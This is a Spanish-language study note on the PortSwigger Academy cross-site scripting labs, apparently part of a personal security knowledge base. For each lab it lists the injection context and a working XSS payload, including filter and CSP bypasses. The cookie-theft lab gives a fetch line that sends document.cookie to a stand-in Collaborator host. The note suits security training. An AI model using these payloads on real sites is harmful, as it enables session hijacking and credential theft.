---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/cross-site-scripting"
formato: curso
leido: 
aliases:
  - PortSwigger XSS
tags:
  - dominio/web
---

# @portswigger-xss-labs

## De qué va

Academy de PortSwigger, módulo **Cross-site scripting**. ~30 labs por tipo (reflejado/almacenado/DOM), por contexto de salida (HTML, atributo, string JS, template literal) y por bypass (tags/atributos bloqueados, escape de comillas, CSP). Ejes en [[MOC - Cross-site scripting]].

El criterio de cuándo cada tipo y qué impacto perseguir se escribe uno; acá quedan contexto y vector de cada lab. La colección de payloads (XSS cheat sheet) alimenta las matrices, no se copia entera.

## Progresión del módulo

Contexto sin codificar (reflejado, almacenado) → DOM por sink (document.write, innerHTML, jQuery, AngularJS) → contextos que exigen romper (atributo, string JS, template literal) → filtros (tags/atributos bloqueados, SVG, canonical link) → escape de comillas/backslash → CSP (dangling markup, bypass) → explotación (robo de cookie/credenciales, CSRF).

## Labs — contexto sin codificar

### Reflected XSS into HTML context with nothing encoded

> [!example]- Solución
> **Aísla:** reflejado, contexto HTML → [[XSS - reflejado]]
> `<script>alert(1)</script>` en el parámetro de búsqueda.

^reflejado-html

### Stored XSS into HTML context with nothing encoded

> [!example]- Solución
> **Aísla:** almacenado → [[XSS - almacenado]]
> `<script>alert(1)</script>` en el comentario del blog.

^almacenado-html

## Labs — DOM por sink

### DOM XSS in document.write sink using source location.search

> [!example]- Solución
> **Aísla:** DOM, sink document.write → [[XSS - DOM-based]]
> La búsqueda va a `document.write` dentro de un `src` de imagen. Romper: `"><svg onload=alert(1)>`.

^dom-documentwrite

### DOM XSS in innerHTML sink using source location.search

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
> `innerHTML` no ejecuta `<script>`. `<img src=x onerror=alert(1)>`.

^dom-innerhtml

### DOM XSS in jQuery anchor href attribute sink using location.search

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
> jQuery escribe la búsqueda en un `href`. Usar `javascript:alert(document.cookie)` en el parámetro `returnPath`.

^dom-jquery-href

### DOM XSS in jQuery selector sink using a hashchange event

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
> `$(location.hash)` en `hashchange`. Entregar vía iframe: `<iframe src="https://TARGET/#" onload="this.src+='<img src=x onerror=print()>'">`.

^dom-jquery-hashchange

### DOM XSS in AngularJS expression

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
> AngularJS evalúa expresiones entre `{{ }}`. `{{$on.constructor('alert(1)')()}}`.

^dom-angularjs

### Reflected DOM XSS

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
> El servidor refleja en JSON que un `eval` procesa. Romper el string y el `eval`: `\"-alert(1)}//`.

^reflejado-dom

### Stored DOM XSS

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
> Comentario pasa por un reemplazo roto que no neutraliza `<>`. `<img src=x onerror=alert(1)>`.

^almacenado-dom

## Labs — romper el contexto

### Reflected XSS into attribute with angle brackets HTML-encoded

> [!example]- Solución
> **Aísla:** contexto de atributo → [[XSS - reflejado]]
> No puede cerrar el tag (`<>` codificados). Agregar un evento al atributo: `"onmouseover="alert(1)` → `" autofocus onfocus=alert(1) x="`.

^atributo-angle-encoded

### Stored XSS into anchor href attribute with double quotes HTML-encoded

> [!example]- Solución
> **Aísla:** [[XSS - almacenado]]
> Sitio web del comentario va a `href`. `javascript:alert(1)`.

^href-almacenado

### Reflected XSS into a JavaScript string with angle brackets HTML-encoded

> [!example]- Solución
> **Aísla:** contexto string JS → [[XSS - reflejado]]
> Romper el string y la sentencia: `'-alert(1)-'` o `'};alert(1)//`.

^string-js-angle-encoded

### DOM XSS in document.write sink inside a select element

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
> Dentro de `<select>`; primero cerrar el select: `</option></select><img src=x onerror=alert(1)>` vía `storeId`.

^dom-select

## Labs — filtros de tags/atributos

### Most tags and attributes blocked

> [!example]- Solución
> **Aísla:** filtro de tags → [[XSS - bypass de filtros]]
> Enumerar con Intruder (tags y eventos permitidos). Suele quedar `<body onresize=print()>` entregado en iframe que redimensiona, o `<iframe onload>`.

^filtro-tags

### All tags blocked except custom ones

> [!example]- Solución
> **Aísla:** [[XSS - bypass de filtros]]
> Tag custom con `onfocus` + autofocus y disparo por fragmento: `<xss id=x onfocus=alert(1) tabindex=1>` + `#x`.

^filtro-custom-tags

### With some SVG markup allowed

> [!example]- Solución
> **Aísla:** [[XSS - bypass de filtros]]
> Enumerar tags/atributos SVG permitidos: `<svg><animatetransform onbegin=alert(1)>` (o `<image href onerror>`).

^filtro-svg

### Reflected XSS in canonical link tag

> [!example]- Solución
> **Aísla:** [[XSS - bypass de filtros]]
> Inyección en `<link rel=canonical href=...>`. `'accesskey='x'onclick='alert(1)` y disparar con la tecla de acceso.

^canonical-link

## Labs — escape de comillas

### JavaScript string with single quote and backslash escaped

> [!example]- Solución
> **Aísla:** [[XSS - reflejado]]
> `'` y `\` escapados pero `</script>` no. Cerrar el bloque script: `</script><script>alert(1)</script>`.

^escape-quote-backslash

### JavaScript string with angle brackets and double quotes encoded and single quotes escaped

> [!example]- Solución
> **Aísla:** [[XSS - reflejado]]
> Sin comillas ni `<>`: usar backslash para romper el escape previo, o disparar sin comillas. `\'-alert(1)//` (el `\` neutraliza el escape de la app).

^escape-doble

### Stored XSS into onclick event with quotes and backslash escaped

> [!example]- Solución
> **Aísla:** [[XSS - almacenado]]
> Contexto `onclick` con casi todo escapado: usar entidades HTML (el atributo las decodifica). `&#x27;&#x29;;alert&#x28;1&#x29;//` tras `http://foo?`.

^onclick-entidades

### Template literal with everything Unicode-escaped

> [!example]- Solución
> **Aísla:** [[XSS - reflejado]]
> Dentro de un template literal backtick: `${alert(1)}`.

^template-literal

## Labs — CSP

### Protected by very strict CSP, with dangling markup attack

> [!example]- Solución
> **Aísla:** dangling markup → [[XSS - dangling markup injection]]
> CSP bloquea scripts; exfiltrar el token CSRF con markup colgante que captura hasta la próxima comilla y lo manda a Collaborator; luego CSRF para cambiar email.

^csp-dangling

### Protected by CSP, with CSP bypass

> [!example]- Solución
> **Aísla:** bypass de CSP → [[XSS - CSP]]
> La CSP confía en un parámetro reflejado que permite inyectar `script-src 'unsafe-inline'` o un nonce controlable. `&token=;script-src 'unsafe-inline'` + `<script>alert(1)</script>`.

^csp-bypass

## Labs — explotación

### Exploiting XSS to steal cookies

> [!example]- Solución
> **Aísla:** impacto, robo de sesión → [[XSS - a robo de sesión]]
> `<script>fetch('https://COLLAB/?c='+document.cookie)</script>` almacenado; usar la cookie robada para suplantar.

^exfil-cookie

### Exploiting XSS to capture passwords

> [!example]- Solución
> **Aísla:** [[XSS - a robo de sesión]]
> Inyectar un input de password falso que el gestor del navegador autocompleta, y exfiltrar su valor por fetch.

^captura-password

### Exploiting XSS to perform CSRF

> [!example]- Solución
> **Aísla:** XSS → CSRF → [[MOC - CSRF]]
> Desde el XSS, leer el token CSRF del DOM y postear el cambio de email con ese token.

^xss-a-csrf

## Qué me llevo

- [ ] Validar → [[XSS - reflejado]] · [[XSS - almacenado]] · [[XSS - DOM-based]] · [[XSS - CSP]] · [[XSS - dangling markup injection]] · [[XSS - bypass de filtros]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Payloads por contexto y por filtro → [[XSS payloads por contexto - matriz de referencia]]

## Notas

Los labs enseñan contexto y bypass; el criterio de cuándo cada tipo es del MOC. [[XSS - mutation XSS]] sale de otras fuentes (no hay lab mXSS estándar). Los labs con enumeración por Intruder (tags/atributos bloqueados, SVG) pueden cambiar de solución exacta según lo que PortSwigger permita hoy.
